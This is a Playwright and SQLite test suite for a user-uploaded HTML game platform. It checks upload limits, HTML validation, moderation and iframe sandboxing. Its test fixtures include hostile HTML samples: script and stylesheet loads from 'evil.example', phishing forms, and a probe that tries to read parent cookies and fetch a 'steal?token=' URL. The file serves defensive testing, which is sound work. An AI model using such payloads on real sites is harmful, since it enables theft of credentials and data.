/**
 * NexoraPlay Sprint 6 Verification Suite: Zero-Ops BYOG AI Cartridge Deck
 *
 * Real Playwright Chromium + SQLite (`node:sqlite`) Edge Worker verification:
 *  1. Offline WebCrypto Ed25519 `supporterKey.js` valid vs tampered payload/signature verification.
 *  2. Cloudflare Pages Functions (`/api/cart/[[id]].js`, `/api/cart/report.js`, `/c/[[id]].js`)
 *     against real SQLite D1 migrations (0001..0004):
 *     - Honest 503 unbound DB + strict Origin gate
 *     - OOM DoS streaming 66 KB body abort (413) & Content-Length fast reject
 *     - Strict HTML safety checks & tag stripping (<iframe>, <object>, <embed>, external <img>)
 *     - 16-char SHA-256 ID, O(1) meta_counters, duplicate upload without rate-limit burn
 *     - Revocable CDN Cache-Control (300s TTL, zero stale-while-revalidate) + caches.default purge
 *     - Two-stage community moderation (3 IPs -> review queue; 5 IPs -> quarantine + cache purge)
 *     - /c/:id 404 + X-Robots-Tag: noindex, nofollow + CSP headers
 *  3. Static validator & Tier 1 `#cart=` < 1,800-char URL share round-trip.
 *  4. Hostile Cartridge Air-Gap Isolation inside `'null'`-origin iframe (0 external requests).
 *  5. Built-in Three.js Demo Cartridge resolving `/vendor/three.module.min.js`.
 *  6. Tier 1 URL share, IndexedDB `.nxvault` backup/restore, Gold Key & FocusTrap modal.
 *  7. Red-Team CSP smuggling & Touch Pad single-keydown invariants.
 */

import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import { fileURLToPath } from 'node:url';
import { chromium } from '@playwright/test';
import { createServer } from 'vite';

import { verifySupporterKey } from '../portal/cartridge/supporterKey.js';
import {
  validateCartridgeHtml,
  encodeCartridgeHash,
  decodeCartridgeHash
} from '../portal/cartridge/cartridgeValidator.js';
import {
  CARTRIDGE_CACHE_CONTROL,
  onRequestGet as cartGet,
  onRequestPost as cartPost,
  __resetFallbackForTests
} from '../functions/api/cart/[[id]].js';
import {
  onRequestPost as cartReportPost,
  onRequestGet as cartReportGet
} from '../functions/api/cart/report.js';
import {
  CARTRIDGE_PAGE_CACHE_CONTROL,
  onRequestGet as cartridgePageGet
} from '../functions/c/[[id]].js';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT_DIR = path.resolve(__dirname, '..');
const PROD_ORIGIN = 'https://nexoraplay.pages.dev';

// Real Ed25519-signed token matching OFFICIAL_SUPPORTER_PUBLIC_KEY_SPKI_B64 (private key stored offline in .secrets/)
const VALID_GOLD_SUPPORTER_KEY =
  'NXGOLD-eyJ0aWVyIjoiZ29sZCIsImhvbGRlciI6IkZvdW5kaW5nIFN1cHBvcnRlciIsImlzc3VlZCI6IjIwMjYtMTItMDMiLCJqdGkiOiJiYjM5ZjAyNGVlZWMiLCJ2IjoxfQ.8unStCFS4A238ZYTMLaorCnDfc_itZ_cKe0EUmSe9BXxUsDMebTr8K-f3di2Z355hzyd9QNbhxOTAzFLlcClBA';

function createSqliteD1Adapter() {
  const sqlite = new DatabaseSync(':memory:');
  for (const rel of [
    'migrations/0001_cartridges_and_scores.sql',
    'migrations/0002_scores_indexes_and_integrity.sql',
    'migrations/0003_best_scores_and_moderation.sql',
    'migrations/0004_review_queue_and_indexes.sql'
  ]) {
    sqlite.exec(fs.readFileSync(path.join(ROOT_DIR, rel), 'utf8'));
  }

  const executedQueries = [];
  return {
    sqlite,
    executedQueries,
    prepare(sql) {
      const normalized = sql.replace(/\s+/g, ' ').trim();
      return {
        bind(...params) {
          return {
            async first() {
              executedQueries.push({ sql: normalized, params });
              const row = sqlite.prepare(normalized).get(...params);
              return row === undefined ? null : { ...row };
            },
            async all() {
              executedQueries.push({ sql: normalized, params });
              const results = sqlite.prepare(normalized).all(...params).map(r => ({ ...r }));
              return { success: true, results };
            },
            async run() {
              executedQueries.push({ sql: normalized, params });
              const info = sqlite.prepare(normalized).run(...params);
              return {
                success: true,
                meta: {
                  changes: Number(info.changes || 0),
                  last_row_id: Number(info.lastInsertRowid || 0)
                }
              };
            }
          };
        }
      };
    }
  };
}

function createAssetsMock() {
  const indexHtml = fs.readFileSync(path.join(ROOT_DIR, 'index.html'), 'utf8');
  const notFoundHtml = fs.readFileSync(path.join(ROOT_DIR, 'public/404.html'), 'utf8');
  return {
    async fetch(req) {
      const u = new URL(req.url);
      if (u.pathname === '/404.html') {
        return new Response(notFoundHtml, {
          status: 200,
          headers: { 'Content-Type': 'text/html; charset=utf-8' }
        });
      }
      return new Response(indexHtml, {
        status: 200,
        headers: { 'Content-Type': 'text/html; charset=utf-8' }
      });
    }
  };
}

console.log('===================================================================');
console.log('  NEXORA PLAY SPRINT 6: BYOG AI CARTRIDGE SECURITY & DECK SUITE    ');
console.log('===================================================================\n');

let passed = 0;
let server;
let browser;

async function runCheck(name, fn) {
  try {
    await fn();
    passed++;
    console.log(`✔ [PASS] ${name}`);
  } catch (err) {
    console.error(`✖ [FAIL] ${name}`);
    console.error(err);
    throw err;
  }
}

function isExternalUrl(url, baseUrl) {
  if (!url) return false;
  if (url.startsWith(baseUrl)) return false;
  if (/^(?:data:|blob:|about:|chrome-extension:|devtools:)/i.test(url)) return false;
  return true;
}

try {
  // ---------------------------------------------------------------------------
  // 1. Offline Ed25519 Supporter Key Verification (Valid vs Tampered)
  // ---------------------------------------------------------------------------
  await runCheck('Ed25519 supporterKey.js: accepts valid NXGOLD key and rejects tampered payload or signature', async () => {
    const validRes = await verifySupporterKey(VALID_GOLD_SUPPORTER_KEY);
    assert.strictEqual(validRes.valid, true, `Valid Ed25519 key must verify (got: ${validRes.error})`);
    assert.strictEqual(validRes.tier, 'gold');
    assert.strictEqual(validRes.holder, 'Founding Supporter');

    const [prefixPayload, sig] = VALID_GOLD_SUPPORTER_KEY.split('.');
    const tamperedPayload = prefixPayload.slice(0, -1) + (prefixPayload.endsWith('Q') ? 'R' : 'Q') + '.' + sig;
    const tamperedPayloadRes = await verifySupporterKey(tamperedPayload);
    assert.strictEqual(tamperedPayloadRes.valid, false, 'Tampered payload must fail Ed25519 verification');

    const tamperedSig = prefixPayload + '.' + (sig.startsWith('R') ? 'S' : 'R') + sig.slice(1);
    const tamperedSigRes = await verifySupporterKey(tamperedSig);
    assert.strictEqual(tamperedSigRes.valid, false, 'Tampered signature must fail Ed25519 verification');

    const bogusRes = await verifySupporterKey('INVALID-KEY');
    assert.strictEqual(bogusRes.valid, false, 'Malformed key prefix must be rejected');
  });

  // ---------------------------------------------------------------------------
  // 2. Cloudflare Edge Cartridge Persistence, OOM Guard, Moderation & /c/:id
  // ---------------------------------------------------------------------------
  await runCheck('Cloudflare /api/cart, /api/cart/report & /c/:id: 503 unbound, OOM 413 abort, strict HTML, deduplication, quarantine & 404', async () => {
    __resetFallbackForTests();
    const db = createSqliteD1Adapter();
    const assets = createAssetsMock();
    const prodEnv = { DB: db, ASSETS: assets, RATE_LIMIT_SALT: 'cart-salt-2026' };
    const sampleHtml = '<!DOCTYPE html><html><head><title>Edge Pong</title></head><body><canvas id="c"></canvas><script>console.log(1)</script></body></html>';

    // Unbound DB fails closed with HTTP 503
    const unboundPost = await cartPost({
      request: new Request(`${PROD_ORIGIN}/api/cart`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '203.0.113.10' },
        body: JSON.stringify({ title: 'Edge Pong', author: 'Tester', html: sampleHtml })
      }),
      env: {}
    });
    assert.strictEqual(unboundPost.status, 503);
    assert.strictEqual(unboundPost.headers.get('Cache-Control'), 'no-store');

    const unboundGet = await cartGet({
      request: new Request(`${PROD_ORIGIN}/api/cart/abcdefghijklmnop`),
      env: {},
      params: { id: ['abcdefghijklmnop'] }
    });
    assert.strictEqual(unboundGet.status, 503);

    // Missing Origin on prod URL rejected with 403
    const missingOriginRes = await cartPost({
      request: new Request(`${PROD_ORIGIN}/api/cart`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'CF-Connecting-IP': '203.0.113.10' },
        body: JSON.stringify({ html: sampleHtml })
      }),
      env: prodEnv
    });
    assert.strictEqual(missingOriginRes.status, 403);

    // OOM DoS check 1: Oversized Content-Length aborts BEFORE reading stream
    let streamTouched = false;
    const neverReadStream = new ReadableStream(
      {
        pull() {
          streamTouched = true;
          return new Promise(() => {});
        }
      },
      new CountQueuingStrategy({ highWaterMark: 0 })
    );
    const clAbortRes = await cartPost({
      request: new Request(`${PROD_ORIGIN}/api/cart`, {
        method: 'POST',
        duplex: 'half',
        headers: {
          'Content-Type': 'application/json',
          'Content-Length': String(200 * 1024),
          Origin: PROD_ORIGIN,
          'CF-Connecting-IP': '203.0.113.11'
        },
        body: neverReadStream
      }),
      env: prodEnv
    });
    assert.strictEqual(clAbortRes.status, 413, 'Oversized Content-Length must return HTTP 413 immediately');
    assert.strictEqual(streamTouched, false, 'Oversized Content-Length must NOT consume request body stream');

    // OOM DoS check 2: Streaming body > 66 KB without Content-Length aborts early at 413
    let chunksSent = 0;
    let streamCanceled = false;
    const hugeChunkStream = new ReadableStream(
      {
        pull(controller) {
          if (chunksSent < 20) {
            chunksSent++;
            controller.enqueue(new Uint8Array(8192).fill(65));
          } else {
            controller.close();
          }
        },
        cancel() {
          streamCanceled = true;
        }
      },
      new CountQueuingStrategy({ highWaterMark: 0 })
    );
    const streamAbortRes = await cartPost({
      request: new Request(`${PROD_ORIGIN}/api/cart`, {
        method: 'POST',
        duplex: 'half',
        headers: {
          'Content-Type': 'application/json',
          Origin: PROD_ORIGIN,
          'CF-Connecting-IP': '203.0.113.11'
        },
        body: hugeChunkStream
      }),
      env: prodEnv
    });
    assert.strictEqual(streamAbortRes.status, 413, 'Streaming body > 66 KB must abort with HTTP 413');
    assert.ok(chunksSent <= 10, `Reader must abort right after 66 KB without buffering all 20 chunks (pulled ${chunksSent})`);
    assert.strictEqual(streamCanceled, true, 'Reader must cancel oversized stream');

    // Strict HTML safety checks (blocks <base>, meta refresh, CSP meta, external <script src>, external <link>, external <form action>)
    const maliciousPayloads = [
      '<!DOCTYPE html><head><base href="https://evil.example/"></head><canvas></canvas>',
      '<!DOCTYPE html><head><meta http-equiv="refresh" content="0;url=https://evil.example"></head><canvas></canvas>',
      '<!DOCTYPE html><head><meta http-equiv="Content-Security-Policy" content="default-src *"></head><canvas></canvas>',
      '<!DOCTYPE html><head><script src="https://evil.example/pwn.js"></script></head><canvas></canvas>',
      '<!DOCTYPE html><head><link href="https://evil.example/steal.css" rel="stylesheet"></head><canvas></canvas>',
      '<!DOCTYPE html><body><form action="https://evil.example/phish"><input name="pw"></form><canvas></canvas></body>'
    ];
    for (const html of maliciousPayloads) {
      const badRes = await cartPost({
        request: new Request(`${PROD_ORIGIN}/api/cart`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '203.0.113.12' },
          body: JSON.stringify({ html })
        }),
        env: prodEnv
      });
      assert.strictEqual(badRes.status, 400, `Malicious HTML must be rejected with 400: ${html}`);
    }

    // Valid upload creates 16-char hash ID and increments meta_counters via trigger (no SELECT COUNT(*))
    const postRes = await cartPost({
      request: new Request(`${PROD_ORIGIN}/api/cart`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '203.0.113.10' },
        body: JSON.stringify({ title: 'Edge Pong', author: 'Tester', html: sampleHtml })
      }),
      env: prodEnv
    });
    assert.strictEqual(postRes.status, 201);
    const created = await postRes.json();
    assert.strictEqual(created.ok, true);
    assert.strictEqual(created.storage, 'd1');
    assert.ok(/^[A-Za-z0-9_-]{16}$/.test(created.id), `Expected 16-char SHA-256 base64url ID (got: ${created.id})`);

    const metaRow = db.sqlite.prepare("SELECT val FROM meta_counters WHERE key = 'cartridges_total'").get();
    assert.strictEqual(Number(metaRow.val), 1, 'meta_counters trigger must track cartridges_total = 1');
    assert.ok(
      !db.executedQueries.some(q => q.sql.startsWith('SELECT COUNT(*) AS cnt FROM cartridges')),
      'Full-table SELECT COUNT(*) FROM cartridges must be replaced by meta_counters'
    );

    // Duplicate upload of identical HTML returns 200 deduplicated WITHOUT consuming rate limit
    const dupRes = await cartPost({
      request: new Request(`${PROD_ORIGIN}/api/cart`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '203.0.113.10' },
        body: JSON.stringify({ title: 'Edge Pong', author: 'Tester', html: sampleHtml })
      }),
      env: prodEnv
    });
    assert.strictEqual(dupRes.status, 200);
    const dupJson = await dupRes.json();
    assert.strictEqual(dupJson.deduplicated, true);
    assert.strictEqual(dupJson.id, created.id);

    // GET /api/cart/:id returns revocable 300s Cache-Control (zero stale-while-revalidate) + caches.default hit
    const edgeCacheStore = new Map();
    const prevCaches = globalThis.caches;
    globalThis.caches = {
      default: {
        async match(req) {
          const entry = edgeCacheStore.get(typeof req === 'string' ? req : req.url);
          if (!entry) return undefined;
          return new Response(entry.body.slice(0), {
            status: entry.status,
            headers: new Headers(entry.headers)
          });
        },
        async put(req, res) {
          const buf = new Uint8Array(await res.arrayBuffer());
          edgeCacheStore.set(typeof req === 'string' ? req : req.url, {
            status: res.status,
            headers: Array.from(res.headers.entries()),
            body: buf
          });
        },
        async delete(req) {
          return edgeCacheStore.delete(typeof req === 'string' ? req : req.url);
        }
      }
    };

    try {
      const getRes = await cartGet({
        request: new Request(`${PROD_ORIGIN}/api/cart/${created.id}`),
        env: prodEnv,
        params: { id: [created.id] }
      });
      assert.strictEqual(getRes.status, 200);
      assert.strictEqual(getRes.headers.get('Cache-Control'), CARTRIDGE_CACHE_CONTROL);
      assert.ok(!getRes.headers.get('Cache-Control').includes('immutable'), 'UGC cartridge cache must be revocable');
      assert.ok(!getRes.headers.get('Cache-Control').includes('stale-while-revalidate'), 'UGC cartridge cache must drop stale-while-revalidate');
      assert.strictEqual(getRes.headers.get('X-Cache'), 'MISS');
      const fetched = await getRes.json();
      assert.strictEqual(fetched.html, sampleHtml);

      const getCachedRes = await cartGet({
        request: new Request(`${PROD_ORIGIN}/api/cart/${created.id}`),
        env: prodEnv,
        params: { id: [created.id] }
      });
      assert.strictEqual(getCachedRes.status, 200);
      assert.strictEqual(getCachedRes.headers.get('X-Cache'), 'HIT');

      // /c/:id shell: valid active ID -> 200 + 300s Cache-Control + X-Robots-Tag: noindex, nofollow + CSP; invalid/missing -> 404 + noindex
      const validPageRes = await cartridgePageGet({
        request: new Request(`${PROD_ORIGIN}/c/${created.id}`),
        env: prodEnv,
        params: { id: [created.id] }
      });
      assert.strictEqual(validPageRes.status, 200);
      assert.strictEqual(validPageRes.headers.get('Cache-Control'), CARTRIDGE_PAGE_CACHE_CONTROL);
      assert.ok(!validPageRes.headers.get('Cache-Control').includes('stale-while-revalidate'));
      assert.strictEqual(validPageRes.headers.get('X-Robots-Tag'), 'noindex, nofollow');
      assert.ok((validPageRes.headers.get('Content-Security-Policy') || '').includes("object-src 'none'"));
      const validHtml = await validPageRes.text();
      assert.ok(validHtml.includes('Edge Pong by Tester'));
      assert.ok(validHtml.includes('name="robots" content="noindex, nofollow"'));
      assert.strictEqual(validHtml.match(/name="robots"/g).length, 1, 'robots meta must not be doubled');

      const validPageCachedRes = await cartridgePageGet({
        request: new Request(`${PROD_ORIGIN}/c/${created.id}`),
        env: prodEnv,
        params: { id: [created.id] }
      });
      assert.strictEqual(validPageCachedRes.status, 200);
      assert.strictEqual(validPageCachedRes.headers.get('X-Cache'), 'HIT');

      const invalidPageRes = await cartridgePageGet({
        request: new Request(`${PROD_ORIGIN}/c/bad!`),
        env: prodEnv,
        params: { id: ['bad!'] }
      });
      assert.strictEqual(invalidPageRes.status, 404, 'Malformed /c/bad! must return HTTP 404');
      assert.strictEqual(invalidPageRes.headers.get('X-Robots-Tag'), 'noindex, nofollow');

      const missingPageRes = await cartridgePageGet({
        request: new Request(`${PROD_ORIGIN}/c/missing_id_123456`),
        env: prodEnv,
        params: { id: ['missing_id_123456'] }
      });
      assert.strictEqual(missingPageRes.status, 404, 'Missing /c/:id must return HTTP 404');
      assert.strictEqual(missingPageRes.headers.get('X-Robots-Tag'), 'noindex, nofollow');

      // GET /api/cart/report returns 405
      const reportGetRes = await cartReportGet();
      assert.strictEqual(reportGetRes.status, 405);

      // Two-stage community abuse moderation:
      //  - 3 unique IPs -> review queue ('review'), cartridge remains active (prevents 3-IP censorship)
      //  - 5 unique IPs -> auto-quarantine ('quarantined') + immediate caches.default purge
      const r1 = await cartReportPost({
        request: new Request(`${PROD_ORIGIN}/api/cart/report`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '198.51.100.1' },
          body: JSON.stringify({ cartridgeId: created.id, reason: 'Phishing test' })
        }),
        env: prodEnv
      });
      assert.strictEqual(r1.status, 200);
      assert.strictEqual((await r1.json()).quarantined, false);

      // Duplicate report from same IPv4 or same IPv6 /64 does NOT advance count
      const r1Dup = await cartReportPost({
        request: new Request(`${PROD_ORIGIN}/api/cart/report`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '198.51.100.1' },
          body: JSON.stringify({ cartridgeId: created.id, reason: 'Duplicate vote' })
        }),
        env: prodEnv
      });
      assert.strictEqual((await r1Dup.json()).uniqueReports, 1);

      const r2 = await cartReportPost({
        request: new Request(`${PROD_ORIGIN}/api/cart/report`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '2001:db8:9999:1::1' },
          body: JSON.stringify({ cartridgeId: created.id, reason: 'DMCA' })
        }),
        env: prodEnv
      });
      assert.strictEqual((await r2.json()).uniqueReports, 2);

      // Same IPv6 /64 SLAAC rotation does NOT advance count to 3!
      const r2Slaac = await cartReportPost({
        request: new Request(`${PROD_ORIGIN}/api/cart/report`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '2001:db8:9999:1:aaaa:bbbb:cccc:dddd' },
          body: JSON.stringify({ cartridgeId: created.id, reason: 'SLAAC spoof' })
        }),
        env: prodEnv
      });
      const r2SlaacJson = await r2Slaac.json();
      assert.strictEqual(r2SlaacJson.uniqueReports, 2);
      assert.strictEqual(r2SlaacJson.quarantined, false);

      // 3rd unique reporter queues cartridge for review WITHOUT censoring it
      const r3 = await cartReportPost({
        request: new Request(`${PROD_ORIGIN}/api/cart/report`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '203.0.113.200' },
          body: JSON.stringify({ cartridgeId: created.id, reason: 'Needs review' })
        }),
        env: prodEnv
      });
      const r3Json = await r3.json();
      assert.strictEqual(r3Json.uniqueReports, 3);
      assert.strictEqual(r3Json.reviewQueued, true);
      assert.strictEqual(r3Json.queueStatus, 'review');
      assert.strictEqual(r3Json.quarantined, false);
      assert.strictEqual(r3Json.status, 'active');

      const queueRow3 = db.sqlite.prepare('SELECT status, report_count FROM cartridge_review_queue WHERE cartridge_id = ?').get(created.id);
      assert.ok(queueRow3 && queueRow3.status === 'review' && queueRow3.report_count === 3);

      // Cartridge still active at 3 reports (zero 3-IP censorship)
      const activeAt3Get = await cartGet({
        request: new Request(`${PROD_ORIGIN}/api/cart/${created.id}`),
        env: prodEnv,
        params: { id: [created.id] }
      });
      assert.strictEqual(activeAt3Get.status, 200);

      // 4th unique reporter remains active under review
      const r4 = await cartReportPost({
        request: new Request(`${PROD_ORIGIN}/api/cart/report`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '203.0.113.202' },
          body: JSON.stringify({ cartridgeId: created.id, reason: 'Additional flag' })
        }),
        env: prodEnv
      });
      const r4Json = await r4.json();
      assert.strictEqual(r4Json.uniqueReports, 4);
      assert.strictEqual(r4Json.quarantined, false);

      // 5th unique reporter triggers quarantine + immediate caches.default purge
      const r5 = await cartReportPost({
        request: new Request(`${PROD_ORIGIN}/api/cart/report`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '203.0.113.203' },
          body: JSON.stringify({ cartridgeId: created.id, reason: 'Confirmed abuse' })
        }),
        env: prodEnv
      });
      const r5Json = await r5.json();
      assert.strictEqual(r5Json.uniqueReports, 5);
      assert.strictEqual(r5Json.quarantined, true);
      assert.strictEqual(r5Json.status, 'quarantined');
      assert.strictEqual(r5Json.queueStatus, 'quarantined');

      const queueRow5 = db.sqlite.prepare('SELECT status, report_count FROM cartridge_review_queue WHERE cartridge_id = ?').get(created.id);
      assert.ok(queueRow5 && queueRow5.status === 'quarantined' && queueRow5.report_count === 5);

      // Edge cache must be purged immediately so BOTH /api/cart/:id and /c/:id return 404 right away (no stale HIT!)
      const quarantinedApiGet = await cartGet({
        request: new Request(`${PROD_ORIGIN}/api/cart/${created.id}`),
        env: prodEnv,
        params: { id: [created.id] }
      });
      assert.strictEqual(quarantinedApiGet.status, 404);

      const quarantinedPageGet = await cartridgePageGet({
        request: new Request(`${PROD_ORIGIN}/c/${created.id}`),
        env: prodEnv,
        params: { id: [created.id] }
      });
      assert.strictEqual(quarantinedPageGet.status, 404);
      assert.strictEqual(quarantinedPageGet.headers.get('X-Robots-Tag'), 'noindex, nofollow');
    } finally {
      globalThis.caches = prevCaches;
    }

    const reuploadBlocked = await cartPost({
      request: new Request(`${PROD_ORIGIN}/api/cart`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '203.0.113.201' },
        body: JSON.stringify({ html: sampleHtml })
      }),
      env: prodEnv
    });
    assert.strictEqual(reuploadBlocked.status, 403);

    // Enforce 5/hr/IP rate limit (203.0.113.10 uploaded 1 unique above + 1 dup -> 4 more unique succeed, 6th returns 429)
    for (let i = 0; i < 4; i++) {
      const r = await cartPost({
        request: new Request(`${PROD_ORIGIN}/api/cart`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '203.0.113.10' },
          body: JSON.stringify({ html: `<!DOCTYPE html><canvas></canvas><script>// ${i}</script>` })
        }),
        env: prodEnv
      });
      assert.strictEqual(r.status, 201, `Upload ${i + 2}/5 should succeed`);
    }
    const sixthRes = await cartPost({
      request: new Request(`${PROD_ORIGIN}/api/cart`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Origin: PROD_ORIGIN, 'CF-Connecting-IP': '203.0.113.10' },
        body: JSON.stringify({ html: '<!DOCTYPE html><canvas></canvas><script>// 6th</script>' })
      }),
      env: prodEnv
    });
    assert.strictEqual(sixthRes.status, 429, '6th unique upload within 1 hour from same IP must return HTTP 429');
    __resetFallbackForTests();
  });

  // ---------------------------------------------------------------------------
  // 3. Static Validator & Tier 1 Hash Codec sanity check
  // ---------------------------------------------------------------------------
  await runCheck('cartridgeValidator.js: strips <base>/<meta refresh>, enforces <= 512 KB, and round-trips Tier 1 #cart= < 1800 chars', async () => {
    const raw = `<!DOCTYPE html><html><head><title>Mini Bounce</title><base href="https://evil.example/"><meta http-equiv="refresh" content="0;url=https://evil.example/"></head><body><canvas id="c" width="320" height="180"></canvas><script>const c=document.getElementById('c').getContext('2d');c.fillStyle='#38bdf8';c.fillRect(0,0,320,180);</script></body></html>`;
    const checked = validateCartridgeHtml(raw);
    assert.strictEqual(checked.valid, true);
    assert.strictEqual(checked.title, 'Mini Bounce');
    assert.ok(!/<base\b/i.test(checked.sanitizedHtml), '<base> must be stripped');
    assert.ok(!/http-equiv\s*=\s*["']?refresh/i.test(checked.sanitizedHtml), '<meta refresh> must be stripped');

    const tooBig = validateCartridgeHtml('<html><body>' + 'x'.repeat(520 * 1024) + '</body></html>');
    assert.strictEqual(tooBig.valid, false, '> 512 KB HTML must be rejected');

    const encoded = await encodeCartridgeHash(raw, { title: 'Mini Bounce', author: 'QA' });
    assert.ok(encoded.fitsTier1 && encoded.length < 1800, `Compact cartridge hash must be < 1,800 chars (got ${encoded.length})`);
    const decoded = await decodeCartridgeHash(encoded.hash);
    assert.strictEqual(decoded.valid, true);
    assert.strictEqual(decoded.title, 'Mini Bounce');
    assert.ok(decoded.html.includes('<canvas id="c"'));
  });

  // ---------------------------------------------------------------------------
  // Start live Vite server + Chromium for Real-Browser Security & Deck Tests
  // ---------------------------------------------------------------------------
  server = await createServer({
    root: ROOT_DIR,
    server: { port: 0, host: '127.0.0.1', strictPort: false },
    logLevel: 'silent'
  });
  await server.listen();
  const { port } = server.httpServer.address();
  const baseUrl = `http://127.0.0.1:${port}`;

  browser = await chromium.launch({ headless: true });

  // ---------------------------------------------------------------------------
  // 4. Hostile Cartridge Air-Gap Isolation inside 'null'-origin iframe
  // ---------------------------------------------------------------------------
  await runCheck('Hostile Cartridge Isolation: blocks fetch(), parent.document, the storage of the site & <form> submit with 0 external requests', async () => {
    const context = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const page = await context.newPage();
    const externalRequests = [];
    page.on('request', (req) => {
      if (isExternalUrl(req.url(), baseUrl)) {
        externalRequests.push(req.url());
      }
    });

    await page.addInitScript(() => {
      if (window.top !== window) return;
      localStorage.setItem('nexora_consent_v1', JSON.stringify({ analytics: false, advertising: false, ts: Date.now() }));
      window.__hostileReport = null;
      window.addEventListener('message', (e) => {
        if (e.data && e.data.type === 'HOSTILE_PROBE_REPORT') {
          window.__hostileReport = e.data.payload;
        }
      });
    });

    await page.goto(`${baseUrl}/`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#header-byog-btn');

    const hostileHtml = `<!DOCTYPE html>
<html>
<head>
  <title>Hostile Probe Cartridge</title>
  <base href="https://example.com/">
  <meta http-equiv="refresh" content="0;url=https://example.com/phish">
</head>
<body>
  <form id="phish-form" action="https://example.com/steal-form" method="POST">
    <input name="password" value="supersecret">
  </form>
  <canvas id="c" width="200" height="100"></canvas>
  <script>
    (async function () {
      const report = {
        origin: String(window.origin),
        parentDocumentBlocked: false,
        seesSiteStorage: 'not read',
        realStorageBlocked: false,
        fetchBlocked: false,
        formSubmitBlocked: false,
        baseCount: document.querySelectorAll('base').length,
        refreshMetaCount: document.querySelectorAll('meta[http-equiv="refresh"]').length
      };

      try {
        void window.parent.document.cookie;
      } catch (e) {
        report.parentDocumentBlocked = true;
      }

      // The frame has a stand-in for localStorage. It must know nothing of the site's own storage...
      window.localStorage.setItem('pwn', '1');
      report.seesSiteStorage = Object.keys(window.localStorage).filter((k) => k !== 'pwn').join() + document.cookie;
      // ...and the browser's real storage stays closed to it, also to a game that goes round the stand-in.
      report.storageOffered = typeof navigator.storage.getDirectory;
      try {
        await StorageManager.prototype.getDirectory.call(navigator.storage);
      } catch (e) {
        report.realStorageBlocked = e.name === 'SecurityError';
      }
      // The saved files of the site are not to be seen either: the frame has an empty stand-in of its own
      report.seesCaches = (await window.caches.keys()).join() + ((await window.caches.match('/')) ? 'the home page' : '');
      // The same for databases: a stand-in of the game's own, where the site's are not to be seen
      report.seesDatabases = (await window.indexedDB.databases()).map((d) => d.name).join();

      try {
        await fetch('https://example.com/steal?token=secret');
      } catch (e) {
        report.fetchBlocked = true;
      }

      try {
        const form = document.getElementById('phish-form');
        const evt = new Event('submit', { bubbles: true, cancelable: true });
        form.dispatchEvent(evt);
        if (evt.defaultPrevented) {
          report.formSubmitBlocked = true;
        }
        try { form.submit(); } catch (_) { report.formSubmitBlocked = true; }
      } catch (e) {
        report.formSubmitBlocked = true;
      }

      window.parent.postMessage({ type: 'HOSTILE_PROBE_REPORT', payload: report }, '*');
    })();
  </script>
</body>
</html>`;

    await page.evaluate(async (html) => {
      const { saveCartridge } = await import('/portal/cartridge/cartridgeVault.js');
      await saveCartridge({ id: 'hostile-probe-01', title: 'Hostile Probe', html });
      await (await caches.open('nexora-probe')).put('/probe-file', new Response('of the site'));
    }, hostileHtml);

    await page.goto(`${baseUrl}/cartridge/hostile-probe-01`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#nexora-cartridge-frame');
    await page.waitForFunction(() => window.__hostileReport !== null, null, { timeout: 6000 });
    await page.waitForTimeout(300);

    const frameAttrs = await page.evaluate(async () => {
      const f = document.getElementById('nexora-cartridge-frame');
      return {
        siteHasCache: await caches.has('nexora-probe'),
        sandbox: f?.getAttribute('sandbox'),
        referrerPolicy: f?.getAttribute('referrerpolicy'),
        pillText: document.getElementById('cartridge-sandbox-pill')?.textContent?.trim() || '',
        report: window.__hostileReport,
        siteHasPwn: localStorage.getItem('pwn'),
        siteHasOwn: localStorage.getItem('nexora_consent_v1') !== null
      };
    });

    assert.strictEqual(frameAttrs.sandbox, 'allow-scripts allow-pointer-lock');
    assert.strictEqual(frameAttrs.referrerPolicy, 'no-referrer');
    assert.ok(frameAttrs.pillText.includes('never type a password'));
    assert.strictEqual(frameAttrs.report.origin, 'null');
    assert.strictEqual(frameAttrs.report.parentDocumentBlocked, true);
    assert.strictEqual(frameAttrs.report.storageOffered, 'undefined', 'a game finds no file storage, so it takes its older way');
    assert.strictEqual(frameAttrs.report.realStorageBlocked, true);
    assert.strictEqual(frameAttrs.siteHasCache, true, 'the site has a saved file the frame could have seen');
    assert.strictEqual(frameAttrs.report.seesCaches, '', 'the frame sees no saved file of the site');
    assert.strictEqual(frameAttrs.report.seesDatabases, '', 'the frame sees no database of the site');
    assert.strictEqual(frameAttrs.report.seesSiteStorage, '', 'the frame reads nothing the site stored');
    assert.strictEqual(frameAttrs.siteHasPwn, null, 'what the game stores never lands in the site\'s own localStorage');
    assert.strictEqual(frameAttrs.siteHasOwn, true);
    assert.strictEqual(frameAttrs.report.fetchBlocked, true);
